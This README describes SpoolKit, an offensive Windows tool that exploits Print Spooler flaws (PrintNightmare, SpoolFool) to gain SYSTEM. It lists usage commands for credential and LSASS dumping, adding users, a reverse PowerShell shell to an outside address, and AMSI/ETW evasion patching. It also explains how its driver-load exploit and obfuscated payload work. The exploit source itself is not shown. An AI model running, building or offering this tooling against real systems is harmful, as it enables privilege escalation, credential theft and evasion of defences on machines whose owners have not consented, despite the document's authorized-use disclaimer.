# SpoolKit

A single C# binary (.NET Framework 4.8) that runs **on the target** to detect every
Windows Print Spooler local-privilege-escalation precondition, classify it, and exploit
the classic driver-load LPE to execute a command as `NT AUTHORITY\SYSTEM`.

**Offense-only.** Authorized engagements only. The tool loads a command-runner DLL into
the Print Spooler and executes a command as SYSTEM — you must have written authorization
for the target.

## What it detects (4-tier classification)

| ID | Primitive | CVE |
|----|-----------|-----|
| A1 | Driver-load LPE | CVE-2021-1675 |
| A2 | PrintNightmare RCE/LPE | CVE-2021-34527 |
| A4 | SpoolFool (spool-dir DLL plant) | CVE-2022-21999 |
| B1 | Config DLL-load (Point & Print) | — |
| B5 | MITM / approved-server spoof (detect-only) | — |
| B3/B4 | BYOVD / GDL traversal | CVE-2021-35449 |

Each vector is classified `not-vulnerable` / `vulnerable-not-exploitable` /
`EXPLOITABLE` / `confirmed`, with evidence (patch build, Point-and-Print policy values,
spooler state, installed drivers).

## Features

- **Detection + classification** — patch/build, `RestrictDriverInstallationToAdministrators`,
  `NoWarningNoElevationOnInstall`, `UpdatePromptSettings`, `EnableLUA`, spooler state,
  and installed printer drivers.
- **Exploitation** — `--exploit classic` (AddPrinterDriverEx → SYSTEM), `--exploit gdl`
  (BYOVD), `--exploit spoolfool`, `--exploit all` (fallback, stop-at-first-SYSTEM).
- **Handoff** — `--dump-creds` (SAM/SYSTEM/SECURITY), `--dump-lsass` (comsvcs MiniDump),
  `--add-user`, `--shell` (reverse PowerShell), `--beacon`.
- **Machine output** — `--machine` / `--quiet` + exit codes (0/1/2) for scripting.
- **Remote triage** — `--scan <cidr>` (SMB/445 reachability).
- **Evasion** — XOR-obfuscated embedded payload + `--evasion` AMSI/ETW patch.
- **Cleanup** — auto + standalone `--cleanup`; the payload removes its own driver
  registration as SYSTEM (so a non-admin run leaves no driver behind).

## Usage

```
SpoolKit.exe --help
```

```
  SpoolKit.exe                                        # detect + classify
  SpoolKit.exe --exploit classic --command whoami /all
  SpoolKit.exe --exploit classic --dump-creds
  SpoolKit.exe --exploit classic --shell 10.0.0.1:4444
  SpoolKit.exe --exploit all --machine --quiet        # script across hosts
  SpoolKit.exe --scan 10.0.0.0/24
```

Exit codes: `0` = exploitable/exploited, `1` = not exploitable/blocked, `2` = error.

## Build

Requires `mono` (`mcs`) and `x86_64-w64-mingw32-gcc`.

```bash
# build the native payload DLL, embed it (XOR-obfuscated), compile the C# tool
python3 deploy.py            # or run the compile() steps manually
```

`deploy.py` builds and uploads via WinRM; see its header for the lab-assumption details
(credentials come from `$SPOOLKIT_PASS`).

## Layout

```
SpoolKit.cs          main tool (detection + exploitation + handoff)
payload/payload.c    native payload DLL (SYSTEM command runner + token duplication)
Payload.cs           auto-generated, XOR-obfuscated embedded payload
deploy.py            build + deploy harness
e2e_test.py          end-to-end test matrix
test_matrix.py       detection classification matrix
lowpriv_test.py      non-admin LPE test helper
```

## How the exploit works

`AddPrinterDriverEx` is called with a `DRIVER_INFO_2` whose `pConfigFile` points at the
payload DLL. The spooler copies the files and loads the DLL into `spoolsv.exe` (SYSTEM).
The payload's `DllMain` spawns a detached thread that duplicates a **full** SYSTEM token
(the spooler token is reduced — no `SeBackupPrivilege`/`SeDebugPrivilege`) and runs the
command under it, then removes its own driver registration.

The vulnerability is present when either the PrintNightmare patch is missing, or the
Point-and-Print policy is weakened (`RestrictDriverInstallationToAdministrators=0` plus
no elevation prompt). `RestrictDriverInstallationToAdministrators` only binds non-admins,
so the exploit succeeds as admin regardless.

## Notes / limitations

- **GDL (BYOVD)** is client-side — on a server the `AddPrinter` trigger is access-denied
  for standard users.
- **SpoolFool** full exploitation is detect-only on patched builds; it needs a
  pre-Feb-2022 target (Server 2022 < 20348.500, Win10 21H2 < 19044.1526, Server 2019 < 17763.2458).
- **`--scan`** is TCP/445 reachability only; full MS-RPRN patch-status fingerprinting is a
  follow-up.
- **Evasion** is lab-grade (XOR payload + AMSI/ETW patch); reflective loading is not implemented.

## Disclaimer

For authorized red-team engagements and security research only. Misuse is the user's
responsibility.
